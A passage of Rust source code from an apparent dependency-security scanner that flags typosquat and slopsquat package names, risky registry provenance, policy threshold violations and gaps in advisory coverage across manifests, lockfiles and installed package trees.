            severity: Severity::Medium,
            title: format!(
                "Possible slopsquat dependency: {} (near '{}')",
                dep.name, near_popular
            ),
            description: format!(
                "The {} dependency '{}' declared in {} is not a known-real package and its \
                 name is shaped like an AI-hallucinated ('slopsquat') name sitting near the \
                 real package '{}'. {}. Verify the package is intentional and exists on its \
                 registry before trusting it. Risk score {}/100 ({}).",
                dep.ecosystem,
                dep.name,
                manifest,
                near_popular,
                reasons.join("; "),
                assessment.risk.score,
                assessment.risk.risk_level,
            ),
            evidence: vec![Evidence::Text {
                detail: format!(
                    "manifest={manifest} package={} ecosystem={} near_popular={near_popular} \
                     reasons=[{}]",
                    dep.name,
                    dep.ecosystem,
                    reasons.join(" | "),
                ),
            }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        });
        return findings;
    }

    // 3 — name resembles a popular package (one edit) with no slopsquat shape
    // and no DB typosquat record. The weakest signal.
    if let NameVsPopular::NearPopular {
        popular_name,
        distance,
    } = &assessment.risk.name_vs_popular
    {
        findings.push(Finding {
            rule_id: RuleId::ThreatPackageSimilarName,
            severity: Severity::Medium,
            title: format!(
                "Dependency name similar to popular package: {} ≈ {}",
                dep.name, popular_name
            ),
            description: format!(
                "The {} dependency '{}' declared in {} is within edit distance {} of the \
                 popular package '{}'. This may be a typosquat or a coincidence — verify the \
                 name is intentional. Risk score {}/100 ({}).",
                dep.ecosystem,
                dep.name,
                manifest,
                distance,
                popular_name,
                assessment.risk.score,
                assessment.risk.risk_level,
            ),
            evidence: vec![Evidence::Text {
                detail: format!(
                    "manifest={manifest} package={} ecosystem={} similar_to={popular_name} \
                     distance={distance}",
                    dep.name, dep.ecosystem
                ),
            }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        });
        return findings;
    }

    // 4 — provenance-only risk (PR #121 fix-list item 2): when no name-shape
    // signal fires but the deterministic score reaches High/Critical purely
    // from registry provenance, the package is risky on registry data alone
    // and must still emit a finding. Thresholds read from
    // `policy.package_policy.*_effective()`; score >= block → High, warn ≤
    // score < block → Medium.
    let warn_score = policy.package_policy.warn_aggregate_score_effective();
    let block_score = policy.package_policy.block_aggregate_score_effective();
    let score = assessment.risk.score;
    let risk_level = assessment.risk.risk_level;
    if score >= warn_score {
        let severity = if score >= block_score {
            Severity::High
        } else {
            Severity::Medium
        };
        // Name the contributing factors, in display order, so the description
        // points at hand-verifiable evidence.
        let factor_labels: Vec<&str> = assessment
            .risk
            .factors
            .iter()
            .filter(|f| f.points > 0)
            .map(|f| f.label.as_str())
            .collect();
        let factor_summary = if factor_labels.is_empty() {
            "registry-API provenance signals".to_string()
        } else {
            factor_labels.join(", ")
        };
        findings.push(Finding {
            rule_id: RuleId::ThreatSuspiciousPackage,
            severity,
            title: format!(
                "High-risk provenance for {} dependency: {} ({}/100, {})",
                dep.ecosystem, dep.name, assessment.risk.score, risk_level,
            ),
            description: format!(
                "The {} dependency '{}' declared in {} has elevated provenance risk \
                 (score {}/100, {}) driven by registry signals rather than a known-bad \
                 name: {}. Review the factor breakdown — run `tirith package explain \
                 {} {}` — and verify the package is intentional before installing.",
                dep.ecosystem,
                dep.name,
                manifest,
                assessment.risk.score,
                risk_level,
                factor_summary,
                dep.ecosystem,
                dep.name,
            ),
            evidence: vec![Evidence::Text {
                detail: format!(
                    "manifest={manifest} package={} ecosystem={} risk_score={} \
                     risk_level={} factors=[{}]",
                    dep.name, dep.ecosystem, assessment.risk.score, risk_level, factor_summary,
                ),
            }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        });
    }

    findings
}

/// Emit `PackagePolicy*` findings for one dependency assessment. Signals are
/// read from the `ApiProvenance` on the breakdown so the scan path's evidence
/// matches the `install_txn` path's.
fn policy_findings_for_assessment(
    assessment: &DependencyAssessment,
    policy: &crate::policy::Policy,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let dep = &assessment.dependency;
    let manifest = &assessment.manifest;
    let pp = &policy.package_policy;
    let provenance: Option<&package_risk::ApiProvenance> = match &assessment.risk.api_signals {
        package_risk::ApiSignals::Available { provenance } => Some(provenance),
        _ => None,
    };

    // `PackagePolicyTyposquatDistance` is an OFFLINE gate (reads
    // `name_vs_popular`, no registry call). Emit it BEFORE the `Some(prov)`
    // gate so a degraded `--online` scan still surfaces typosquat findings; the
    // API-backed gates below all require provenance.
    if let Some(max_dist) = pp.block_typosquat_distance {
        if let package_risk::NameVsPopular::NearPopular {
            popular_name,
            distance,
        } = &assessment.risk.name_vs_popular
        {
            if (*distance as u32) <= max_dist {
                out.push(Finding {
                    rule_id: RuleId::PackagePolicyTyposquatDistance,
                    severity: Severity::High,
                    title: format!(
                        "Typosquat distance below policy threshold: {} '{}' ≈ '{}'",
                        dep.ecosystem, dep.name, popular_name,
                    ),
                    description: format!(
                        "Dependency '{}' declared in {manifest} is edit-distance {distance} from \
                         the popular {} package '{popular_name}', at or below the policy \
                         threshold {max_dist}.",
                        dep.name, dep.ecosystem,
                    ),
                    evidence: vec![Evidence::Text {
                        detail: format!(
                            "manifest={manifest} package={} ecosystem={} similar_to={popular_name} \
                             distance={distance} threshold={max_dist}",
                            dep.name, dep.ecosystem,
                        ),
                    }],
                    human_view: None,
                    agent_view: None,
                    mitre_id: None,
                    custom_rule_id: None,
                });
            }
        }
    }

    let Some(prov) = provenance else {
        return out;
    };

    // PackagePolicyNotFound — registry-confirmed 404 + block_not_found
    if pp.block_not_found
        && matches!(
            prov.package_existence,
            package_risk::PackageExistence::NotFound
        )
    {
        out.push(Finding {
            rule_id: RuleId::PackagePolicyNotFound,
            severity: Severity::High,
            title: format!(
                "Package not found: {} '{}' (policy block_not_found)",
                dep.ecosystem, dep.name
            ),
            description: format!(
                "Dependency '{}' declared in {manifest} was not found in the {} registry \
                 (HTTP 404). Policy `block_not_found: true` requires this to block.",
                dep.name, dep.ecosystem,
            ),
            evidence: vec![Evidence::Text {
                detail: format!(
                    "manifest={manifest} package={} ecosystem={} existence=not_found",
                    dep.name, dep.ecosystem
                ),
            }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        });
    }

    // PackagePolicyNewerThanDays — package_age_days vs thresholds
    if let Some(age_days) = prov.package_age_days {
        let warn_d = Some(pp.warn_newer_than_days_effective());
        let block_d = pp.block_newer_than_days;
        let (fired, sev) = match (block_d, warn_d) {
            (Some(b), _) if (age_days as u32) <= b => (true, Severity::High),
            (_, Some(w)) if (age_days as u32) <= w => (true, Severity::Medium),
            _ => (false, Severity::Medium),
        };
        if fired {
            out.push(Finding {
                rule_id: RuleId::PackagePolicyNewerThanDays,
                severity: sev,
                title: format!(
                    "Dependency newer than policy threshold: {} '{}' ({} day{})",
                    dep.ecosystem,
                    dep.name,
                    age_days,
                    if age_days == 1 { "" } else { "s" },
                ),
                description: format!(
                    "Dependency '{}' declared in {manifest} was first published {age_days} day(s) \
                     ago — trips warn_newer_than_days={:?} / block_newer_than_days={:?}.",
                    dep.name, warn_d, block_d,
                ),
                evidence: vec![Evidence::Text {
                    detail: format!(
                        "manifest={manifest} package={} ecosystem={} package_age_days={age_days} \
                         warn_threshold={warn_d:?} block_threshold={block_d:?}",
                        dep.name, dep.ecosystem,
                    ),
                }],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            });
        }
    }

    // PackagePolicyLowDownloads
    if let (Some(dl), Some(low)) = (prov.recent_downloads, pp.warn_low_downloads_below) {
        if dl <= low as u64 {
            out.push(Finding {
                rule_id: RuleId::PackagePolicyLowDownloads,
                severity: Severity::Medium,
                title: format!(
                    "Dependency has low recent downloads: {} '{}' ({})",
                    dep.ecosystem, dep.name, dl,
                ),
                description: format!(
                    "Dependency '{}' declared in {manifest} reports {dl} recent downloads, at or \
                     below the policy threshold {low}.",
                    dep.name,
                ),
                evidence: vec![Evidence::Text {
                    detail: format!(
                        "manifest={manifest} package={} ecosystem={} recent_downloads={dl} threshold={low}",
                        dep.name, dep.ecosystem,
                    ),
                }],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            });
        }
    }

    // PackagePolicyUnknownPackageWithInstallScripts
    if pp.block_install_scripts_for_unknown_packages
        && matches!(
            assessment.risk.name_vs_popular,
            package_risk::NameVsPopular::Unknown
        )
    {
        if let Some(iss) = prov.install_script_signals.as_ref() {
            if iss.has_network_call || iss.has_shell_spawn {
                out.push(Finding {
                    rule_id: RuleId::PackagePolicyUnknownPackageWithInstallScripts,
                    severity: Severity::High,
                    title: format!(
                        "Unknown {} dependency ships install-time scripts: '{}'",
                        dep.ecosystem, dep.name,
                    ),
                    description: format!(
                        "Dependency '{}' declared in {manifest} is not a known-popular {} name and \
                         its install scripts include a network call or shell spawn.",
                        dep.name, dep.ecosystem,
                    ),
                    evidence: vec![Evidence::Text {
                        detail: format!(
                            "manifest={manifest} package={} ecosystem={} has_network_call={} has_shell_spawn={}",
                            dep.name, dep.ecosystem, iss.has_network_call, iss.has_shell_spawn,
                        ),
                    }],
                    human_view: None,
                    agent_view: None,
                    mitre_id: None,
                    custom_rule_id: None,
                });
            }
        }
    }

    // OSV advisories, dependency confusion and new owners.
    out.extend(crate::package_online::findings(
        dep.ecosystem,
        &dep.name,
        Some(manifest),
        prov,
        pp,
    ));

    // PackagePolicyTyposquatDistance is emitted at the top of this function
    // BEFORE the `Some(prov)` gate — see the comment there for rationale.

    out
}

/// Why `ecosystem scan` could not score a manifest, or a note about a partial
/// result. Surfaced in the report so a scan is honest about its coverage.
#[derive(Debug, Clone, Serialize)]
pub struct ScanNote {
    /// The manifest the note concerns, when it concerns one.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub manifest: Option<String>,
    /// The human-readable note.
    pub note: String,
}

/// The complete result of an `ecosystem scan`.
#[derive(Debug, Clone, Serialize)]
pub struct EcosystemScanReport {
    /// The scan root (directory or file) the scan was given.
    pub scan_root: String,
    /// Which mode the scan ran in — `"manifests"`, `"installed"`, or
    /// `"specific_lockfile"`. The two CLI surfaces emit byte-identical output.
    pub mode: &'static str,
    /// The manifest files discovered and parsed.
    pub manifests: Vec<String>,
    /// Total declared dependencies discovered across all manifests.
    pub dependency_count: usize,
    /// The per-dependency assessments, in a stable order.
    pub assessments: Vec<DependencyAssessment>,
    /// Whether the registry-API (`--online`) signals were used.
    pub online: bool,
    /// Notes about coverage — unreadable manifests, truncation, missing DB.
    pub notes: Vec<ScanNote>,
    /// B5: installed-distribution integrity, in `--installed` mode only. Carries
    /// the per-distribution RECORD verification and the cross-distribution
    /// ownership findings. `skip_serializing_if = Option::is_none` so the
    /// manifest/lockfile modes (which never compute it) keep byte-identical JSON.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub integrity: Option<InstalledIntegrityReport>,
    /// The verdict: every finding from every non-allowlisted dependency.
    pub verdict: Verdict,
}

/// How a scan resolves the registry-API state per dependency. Supplied by the
/// CLI layer so the core stays free of network / env knowledge.
pub enum OnlineMode<'a> {
    /// Offline scan — API signals are [`ApiSignals::NotComputed`].
    Off,
    /// `--online` scan — the (offline-safe) closure resolves each
    /// `(ecosystem, name, exact version)` to its [`ApiSignals`], called at most
    /// once for each. No version when the project declares only a range.
    Resolver(&'a dyn Fn(Ecosystem, &str, Option<&str>) -> ApiSignals),
}

/// What an `ecosystem_scan` operates on. The engine has one entry point
/// ([`scan`]); the mode picks which inputs feed the per-package scoring loop.
/// Two CLI surfaces share `scan` and differ only in the mode they pass.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub enum ScanMode {
    /// Walk the project root for dependency *manifests* (the shipping behavior).
    #[default]
    Manifests,
    /// Walk *installed* trees (`node_modules`, `site-packages`, `vendor`,
    /// `Cargo.lock`) — what is actually on disk, which can drift from intent.
    Installed,
    /// Parse the given file directly as a lockfile (the `package scan
    /// --lockfile <path>` form).
    SpecificLockfile(PathBuf),
}

impl ScanMode {
    /// The short, stable label for `--format json`'s top-level `mode` field.
    pub fn as_str(&self) -> &'static str {
        match self {
            ScanMode::Manifests => "manifests",
            ScanMode::Installed => "installed",
            ScanMode::SpecificLockfile(_) => "specific_lockfile",
        }
    }
}

/// Inputs to [`scan`] — a struct so the signature stays stable.
pub struct ScanRequest<'a> {
    /// The directory or single manifest file to scan.
    pub root: &'a Path,
    /// The loaded threat DB, or `None` (scan still runs; signals fall back to
    /// "unknown" and a note is added).
    pub db: Option<&'a ThreatDb>,
    /// The registry-API resolution mode.
    pub online: OnlineMode<'a>,
    /// `true` when a `(ecosystem, name)` pair is allowlisted and suppressed.
    pub is_allowlisted: &'a dyn Fn(Ecosystem, &str) -> bool,
    /// Which input the scan operates on. Defaults to [`ScanMode::Manifests`].
    pub mode: ScanMode,
    /// Cap on installed entries in [`ScanMode::Installed`]; `0` = unbounded.
    /// Ignored for the other modes.
    pub installed_max_entries: usize,
    /// The active policy for the `PackagePolicy*` rule paths and the
    /// configurable thresholds. `None` keeps the `Policy::default()` baseline.
    pub policy: Option<&'a crate::policy::Policy>,
}

/// Run an `ecosystem scan` over `request.root` and return the full report.
/// The single entry point: discovers manifests, parses and scores every
/// dependency, folds in [`slopsquat`], and assembles a [`Verdict`]. Never
/// panics; a malformed manifest is skipped with a note.
pub fn scan(request: &ScanRequest) -> EcosystemScanReport {
    let root_display = request.root.display().to_string();
    // This scanner does not run the command engine's catch-all refusal rule.
    // Refuse before collection, allowlisting, or any registry lookups, even
    // when there are no dependencies on which a threshold could fire.
    if let Some(policy) = request.policy.filter(|p| p.effective_unavailable()) {
        let finding = Finding {
            rule_id: RuleId::AnalysisIncomplete,
            severity: Severity::High,
            title: "Effective policy is unavailable".into(),
            description: "Tirith could not validate the effective policy. Dependency discovery and scoring were not run.".into(),
            evidence: Vec::new(),
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        };
        let mut verdict = Verdict::from_findings(vec![finding], 0, Timings::default());
        verdict.policy_path_used = policy.path.clone();
        return EcosystemScanReport {
            scan_root: root_display,
            mode: request.mode.as_str(),
            manifests: Vec::new(),
            dependency_count: 0,
            assessments: Vec::new(),
            online: false,
            notes: Vec::new(),
            integrity: None,
            verdict,
        };
    }

    let mut notes: Vec<ScanNote> = Vec::new();

    if request.db.is_none() {
        notes.push(ScanNote {
            manifest: None,
            note: "the local threat database is not installed — popular-package and \
                   typosquat signals are unavailable, so scoring is weaker. Run \
                   `tirith threat-db update` to install it."
                .to_string(),
        });
    }

    // Dispatch on mode → (manifest_labels, declared_deps). Downstream scoring +
    // verdict assembly is mode-independent (the byte-identical-JSON invariant).
    let (mut manifest_labels, mut declared, scan_gaps) = match &request.mode {
        ScanMode::Manifests => collect_from_manifests(request, &mut notes),
        ScanMode::Installed => collect_from_installed_tree(request, &mut notes),
        ScanMode::SpecificLockfile(path) => collect_from_specific_lockfile(path, &mut notes),
    };

    // Stable order across runs and CLI surfaces — sort again at the dispatch
    // boundary so we don't rely on per-walker ordering.
    manifest_labels.sort();
    manifest_labels.dedup();
    declared.sort_by(|(a, am), (b, bm)| {
        am.cmp(bm)
            .then_with(|| a.ecosystem.to_string().cmp(&b.ecosystem.to_string()))
            .then_with(|| a.name.cmp(&b.name))
    });

    let dependency_count = declared.len();
    let truncated = declared.len() > MAX_DEPENDENCIES;
    if truncated {
        notes.push(ScanNote {
            manifest: None,
            note: format!(
                "{} dependencies declared; scoring was capped at {MAX_DEPENDENCIES}.",
                declared.len()
            ),
        });
        declared.truncate(MAX_DEPENDENCIES);
    }

    // Score each dependency; the registry-API resolver is memoized per package.
    let online = matches!(request.online, OnlineMode::Resolver(_));
    let mut api_cache: ApiCache = std::collections::HashMap::new();
    let mut assessments = Vec::with_capacity(declared.len());

    for (dep, manifest) in declared {
        let assessment = assess_dependency(&dep, &manifest, request, &mut api_cache);
        assessments.push(assessment);
    }

    // Missing package age is distinct from a wholly unavailable lookup:
    // the registry may still have supplied useful release evidence.
    let mut unavailable = 0;
    let mut sample_reason = None;
    let mut age_gaps = Vec::new();
    let mut age_example = None;

    // Assemble the verdict: every finding from every assessment.
    let default_policy;
    let effective_policy = if let Some(policy) = request.policy {
        policy
    } else {
        default_policy = crate::policy::Policy::default();
        &default_policy
    };
    let scoped_rules = !effective_policy.allowlist_rules.is_empty();
    let age_rule = std::cell::LazyCell::new(|| RuleId::PackagePolicyNewerThanDays.to_string());
    let mut findings = ecosystem_coverage_gap_findings(&scan_gaps, request.policy);
    for assessment in &assessments {
        let api = &assessment.risk.api_signals;
        let registry_gap = match api {
            ApiSignals::Unavailable { reason } => Some(reason),
            ApiSignals::Available { provenance } => provenance.registry_gap.as_ref(),
            ApiSignals::NotComputed { .. } => None,
        };
        if let Some(reason) = registry_gap {
            unavailable += 1;
            sample_reason.get_or_insert(reason);
        }
        if assessment.allowlisted {
            continue;
        }
        let dep = &assessment.dependency;
        let mut dep_findings = findings_for(assessment, effective_policy);
        dep_findings.extend(policy_findings_for_assessment(assessment, effective_policy));
        // repo-0380: rule-scoped entries suppress only their own rule.
        if scoped_rules {
            dep_findings.retain(|f| {
                !rule_scoped_allowlisted(
                    effective_policy,
                    dep.ecosystem,
                    &dep.name,
                    &f.rule_id.to_string(),
                )
            });
        }
        findings.extend(dep_findings);

        let Some(reason) =
            crate::registry_api::package_age_policy_gap(api, &effective_policy.package_policy)
        else {
            continue;
        };
        if scoped_rules
            && rule_scoped_allowlisted(effective_policy, dep.ecosystem, &dep.name, &age_rule)
        {
            continue;
        }
        age_example.get_or_insert((&dep.name, reason));
        age_gaps.push(Evidence::Text {
            detail: format!(
                "manifest={} package={} ecosystem={} package_age_days=unknown: {reason}",
                assessment.manifest, dep.name, dep.ecosystem,
            ),
        });
    }

    if let Some(reason) = sample_reason {
        notes.push(ScanNote {
            manifest: None,
            note: format!(
                "registry-API provenance was unavailable for {unavailable} of {} dependency/dependencies \
                 — the --online half of the scan was degraded for them (e.g. {reason}). \
                 Those packages were scored with offline signals only.",
                assessments.len(),
            ),
        });
    }
    // A gap must stop a run whose policy asks for a complete one.
    let requires_complete = effective_policy.scan.require_complete
        || matches!(effective_policy.fail_mode, crate::policy::FailMode::Closed);
    let mut required_gaps = Vec::new();
    let (osv_note, osv_gap) = advisory_coverage(&assessments);
    notes.extend(osv_note);
    if let Some(gap) = osv_gap {
        if requires_complete {
            required_gaps.push(gap);
        } else {
            findings.push(gap);
        }
    }
    if let Some((name, reason)) = age_example {
        // A large offline tree needs one explanation, not one warning per
        // package. Keep each affected dependency in the structured evidence.
        notes.push(ScanNote {
            manifest: None,
            note: format!(
                "package age was unknown for {} of {} assessed dependencies (e.g. '{name}': {reason}).",
                age_gaps.len(),
                assessments.len(),
            ),
        });
        let gap = Finding {
            rule_id: RuleId::AnalysisIncomplete,
            severity: Severity::Medium,
            title: "Package age policy could not be evaluated".into(),
            description: "The registry must establish when the package was first published. \
                          A release date alone cannot establish whether the package meets the \
                          configured age thresholds."
                .into(),
            evidence: age_gaps,
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        };
        if requires_complete {
            required_gaps.push(gap);
        } else {
            findings.push(gap);
        }
    }

    // B5 installed-distribution integrity: only in `--installed` mode (the
    // manifest/lockfile modes do not have a real installed tree to verify). The
    // pass builds the ownership index once per site-packages root, runs the lax
    // installed-RECORD verifier per distribution, scans the site root for startup
    // hooks, and correlates the granular signals into one
    // `PythonInstalledIntegrityViolation` finding folded into the same verdict.
    let integrity = if matches!(request.mode, ScanMode::Installed) {
        let report = collect_installed_integrity(request.root, request.installed_max_entries);
        findings.extend(report.correlated_findings(effective_policy));
        // B6: the startup-hook execution correlation (the two startup findings)
        // runs over the same report's startup signals, folded into the same
        // verdict so policy overrides apply uniformly.
        findings.extend(report.startup_correlated_findings());
        // B7: the native import-execution-chain findings (built per native module
        // during the walk) fold into the same verdict, so their Critical action and
        // any policy overrides apply uniformly with the B5/B6 findings.
        findings.extend(report.native_correlated_findings());
        Some(report)
    } else {
        None
    };

    // tier_reached is 3 — `ecosystem scan` does the full analysis. Assemble via
    // the shared finalizer so policy `action_overrides` (and severity overrides
    // and paranoia) are honored here, not only on the engine hot path.
    let mut verdict = crate::escalation::finalize_static_verdict(
        findings,
        effective_policy,
        3,
        Timings::default(),
    );
    // As in install planning, a blanket severity downgrade must not waive
    // an explicit fail-closed coverage requirement.
    for mut gap in required_gaps {
        gap.severity = effective_policy
            .severity_override(&gap.rule_id)
            .unwrap_or(Severity::High)
            .max(Severity::High);
        verdict.findings.push(gap);
        verdict.action = Action::Block;
    }

    EcosystemScanReport {
        scan_root: root_display,
        manifests: manifest_labels,
        dependency_count,
        assessments,
        online,
        notes,
        integrity,
        verdict,
        mode: request.mode.as_str(),
    }
}

/// Whether OSV was asked about every dependency. "No risks found" must not also
/// stand for "not asked": what the project leaves open becomes a note, what OSV
/// did not answer a finding.
fn advisory_coverage(assessments: &[DependencyAssessment]) -> (Option<ScanNote>, Option<Finding>) {
    // `package.json` names a range, the lockfile next to it the version.
    let exact: std::collections::HashSet<(Ecosystem, &str)> = assessments
        .iter()
        .map(|assessment| &assessment.dependency)
        .filter(|dep| dep.version.exact_version().is_some())
        .map(|dep| (dep.ecosystem, dep.name.as_str()))
        .collect();
    let mut left_out = 0usize;
    let mut left_out_reason = None;
    let mut unanswered = Vec::new();
    let mut unanswered_reason = None;
    for assessment in assessments {
        let ApiSignals::Available { provenance } = &assessment.risk.api_signals else {
            continue;
        };
        if assessment.allowlisted
            || provenance.package_existence == package_risk::PackageExistence::NotFound
        {
            continue;
        }
        let dep = &assessment.dependency;
        match &provenance.osv_state {
            OsvLookupState::Verified => {}
            OsvLookupState::NotChecked | OsvLookupState::NotApplicable(_)
                if dep.version.exact_version().is_none()
                    && exact.contains(&(dep.ecosystem, dep.name.as_str())) => {}
            OsvLookupState::NotChecked => {
                left_out += 1;
                left_out_reason.get_or_insert("the project names no exact version");
            }
            OsvLookupState::NotApplicable(reason) => {
                left_out += 1;
                left_out_reason.get_or_insert(reason);
            }
            OsvLookupState::Unavailable(reason) => {
                unanswered_reason.get_or_insert(reason);
                unanswered.push(Evidence::Text {
                    detail: format!(
                        "manifest={} package={} ecosystem={} advisories=unknown: {reason}",
                        assessment.manifest, dep.name, dep.ecosystem,
                    ),
                });
            }
        }
    }
    let note = left_out_reason.map(|reason| ScanNote {
        manifest: None,
        note: format!(
            "known vulnerabilities were not looked up for {left_out} of {} dependencies \
             (e.g. {reason}).",
            assessments.len(),
        ),
    });
    let gap = unanswered_reason.map(|reason| Finding {
        rule_id: RuleId::AnalysisIncomplete,
        severity: Severity::Medium,
        title: "Known vulnerabilities could not be looked up".into(),
        description: format!(
            "OSV gave no complete answer for {} of {} dependencies (e.g. {reason}). They may have \
             known vulnerabilities, or be known malware, that this scan does not show. Run it \
             again.",
            unanswered.len(),
            assessments.len(),
        ),
        evidence: unanswered,
        human_view: None,
        agent_view: None,
        mitre_id: None,
        custom_rule_id: None,
    });
    (note, gap)
}

/// Match the global package allowlist for [`ScanRequest::is_allowlisted`].
/// Rule-scoped entries must never suppress a whole dependency.
pub fn package_allowlisted(policy: &crate::policy::Policy, eco: Ecosystem, name: &str) -> bool {
    package_patterns_match(&policy.allowlist, eco, name)
}

/// Match a bare name or `ecosystem:name` exactly. Only the qualifier is
/// universally case-insensitive; Go module paths and gem names retain case.
fn package_patterns_match(patterns: &[String], eco: Ecosystem, name: &str) -> bool {
    use crate::registry_api::canonical_registry_name;

    let qualifier = std::cell::LazyCell::new(|| eco.to_string());
    let pypi_name = std::cell::LazyCell::new(|| canonical_registry_name(eco, name));
    patterns.iter().any(|entry| {
        let entry = entry.trim();
        let pattern = match entry.split_once(':') {
            Some((prefix, bare)) if prefix.eq_ignore_ascii_case(&qualifier) => bare,
            Some(_) => return false,
            None => entry,
        };
        match eco {
            Ecosystem::Npm | Ecosystem::Crates => pattern.eq_ignore_ascii_case(name),
            Ecosystem::PyPI => {
                pattern.eq_ignore_ascii_case(name)
                    || canonical_registry_name(eco, pattern) == *pypi_name
            }
            _ => pattern == name,
        }
    })
}

/// repo-0380: suppress only the named rule for the matching dependency.
fn rule_scoped_allowlisted(
    policy: &crate::policy::Policy,
    eco: Ecosystem,
    name: &str,
    rule_id: &str,
) -> bool {
    policy.allowlist_rules.iter().any(|rule| {
        rule.rule_id.eq_ignore_ascii_case(rule_id)
            && package_patterns_match(&rule.patterns, eco, name)
    })
}

// Per-mode collectors all return (manifest_labels, declared_deps) in the same
// shape so the downstream scoring loop is mode-independent.

/// Walk `request.root` for dependency manifests and parse each one — the
/// shipping `ecosystem scan` behavior.
fn collect_from_manifests(
    request: &ScanRequest,
    notes: &mut Vec<ScanNote>,
) -> (
    Vec<String>,
    Vec<(DeclaredDependency, String)>,
    Vec<crate::scan::CoverageGap>,
) {
    let (manifests, mut gaps) = discover_manifests_with_gaps(request.root);
    if manifests.is_empty() {
        notes.push(ScanNote {
            manifest: None,
            note: "no dependency manifests found (looked for package.json, \
                   package-lock.json, requirements*.txt, pyproject.toml, Cargo.toml, \
                   go.mod, Gemfile)."
                .to_string(),
        });
    }

    let mut declared: Vec<(DeclaredDependency, String)> = Vec::new();
    let mut manifest_labels: Vec<String> = Vec::new();
    let mut budget = ScanReadBudget::new();
    let mut includes_resolved = 0usize;
    let canonical_root = std::fs::canonicalize(request.root).ok();
    for manifest in &manifests {
        let rel = relative_label(request.root, &manifest.path);
        manifest_labels.push(rel.clone());
        parse_one_manifest(
            manifest,
            &rel,
            &mut declared,
            notes,
            &mut budget,
            &mut gaps,
            &mut includes_resolved,
            canonical_root.as_deref(),
            0,
        );
    }
    (manifest_labels, declared, gaps)
}

/// Read a single lockfile by path (the `--lockfile <path>` form). An
/// unrecognized file produces a note rather than an empty scan.
fn collect_from_specific_lockfile(
    path: &Path,
    notes: &mut Vec<ScanNote>,
) -> (
    Vec<String>,
    Vec<(DeclaredDependency, String)>,
    Vec<crate::scan::CoverageGap>,
) {
    if !path.exists() {
        notes.push(ScanNote {
            manifest: None,
            note: format!("lockfile not found: {}", path.display()),
        });
        return (Vec::new(), Vec::new(), Vec::new());
    }
    let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
        notes.push(ScanNote {
            manifest: None,
            note: format!("lockfile has no readable file name: {}", path.display()),
        });
        return (Vec::new(), Vec::new(), Vec::new());
    };
    let Some(kind) = ManifestKind::from_file_name(name) else {
        notes.push(ScanNote {
            manifest: None,
            note: format!(
                "lockfile '{}' is not a recognized manifest format (expected one of \
                 package.json, package-lock.json, requirements*.txt, pyproject.toml, \
                 Cargo.toml, go.mod, Gemfile).",
                path.display()
            ),
        });
        return (Vec::new(), Vec::new(), Vec::new());
    };
    let discovered = DiscoveredManifest {
        path: path.to_path_buf(),
        kind,
    };
    let label = path.display().to_string();
    let mut declared: Vec<(DeclaredDependency, String)> = Vec::new();
    let mut budget = ScanReadBudget::new();
    let mut gaps = Vec::new();
    let mut includes_resolved = 0usize;
    let canonical_root = path.parent().and_then(|p| std::fs::canonicalize(p).ok());
    parse_one_manifest(
        &discovered,
        &label,
        &mut declared,
        notes,
        &mut budget,
        &mut gaps,
        &mut includes_resolved,
        canonical_root.as_deref(),
        0,
    );
    (vec![label], declared, gaps)
}

/// Walk installed-tree directories under `request.root` and synthesize
/// per-package declarations. Looks for `node_modules/` (npm), `site-packages/`
/// `.dist-info/METADATA` (PyPI), `vendor/` (Go), and the root `Cargo.lock`
/// (Rust). Respects `request.installed_max_entries`, noting any truncation.
fn collect_from_installed_tree(
    request: &ScanRequest,
    notes: &mut Vec<ScanNote>,
) -> (
    Vec<String>,
    Vec<(DeclaredDependency, String)>,
    Vec<crate::scan::CoverageGap>,
) {
    let mut declared: Vec<(DeclaredDependency, String)> = Vec::new();
    let mut manifest_labels: Vec<String> = Vec::new();
    let cap = if request.installed_max_entries == 0 {
        usize::MAX
    } else {
        request.installed_max_entries
    };
    let mut truncated_at: Option<usize> = None;

    let label_for = |p: &Path| -> String { relative_label(request.root, p) };

    // npm: node_modules/<scope?>/<pkg>/package.json
    let node_modules = request.root.join("node_modules");
    if node_modules.is_dir() {
        walk_node_modules(
            &node_modules,
            cap,
            &mut declared,
            &mut manifest_labels,
            &mut truncated_at,
            &label_for,
        );
    }

    // PyPI: site-packages/<dist>.dist-info/METADATA (the CLI passes
    // `VIRTUAL_ENV` as the scan root separately).
    for sp in find_site_packages_dirs(request.root) {
        if truncated_at.is_some() {
            break;
        }
        walk_site_packages(
            &sp,
            cap,
            &mut declared,
            &mut manifest_labels,
            &mut truncated_at,
            &label_for,
        );
    }

    // Go: vendor/<host>/<owner>/<mod>/
    if truncated_at.is_none() {
        let vendor = request.root.join("vendor");
        if vendor.is_dir() {
            walk_vendor_go(
                &vendor,
                cap,
                &mut declared,
                &mut manifest_labels,
                &mut truncated_at,
                &label_for,
            );
        }
    }

    // Rust: Cargo.lock at the workspace root
    if truncated_at.is_none() {
        let lock = request.root.join("Cargo.lock");
        if lock.is_file() {
            if let Ok(text) = std::fs::read_to_string(&lock) {
                let label = label_for(&lock);
                manifest_labels.push(label.clone());
                for dep in parse_cargo_lock(&text) {
                    if declared.len() >= cap {
                        truncated_at = Some(cap);
                        break;
                    }
                    declared.push((dep, label.clone()));
                }
            }
        }
    }

    let mut gaps: Vec<crate::scan::CoverageGap> = Vec::new();
    if let Some(at) = truncated_at {
        notes.push(ScanNote {
            manifest: None,
            note: format!(
                "results truncated at {at} installed entries; pass \
                 `--max-installed-entries 0` to disable the cap (slow)."
            ),
        });
        // A note is advisory; the invariant is that a budget-capped input can
        // never look provably clean. Surface the truncation as a coverage gap
        // so it becomes a policy-aware AnalysisIncomplete finding, exactly as
        // manifests mode reports its own caps.
        gaps.push(crate::scan::CoverageGap {
            location: crate::location::SubjectLocation::installed(request.root),
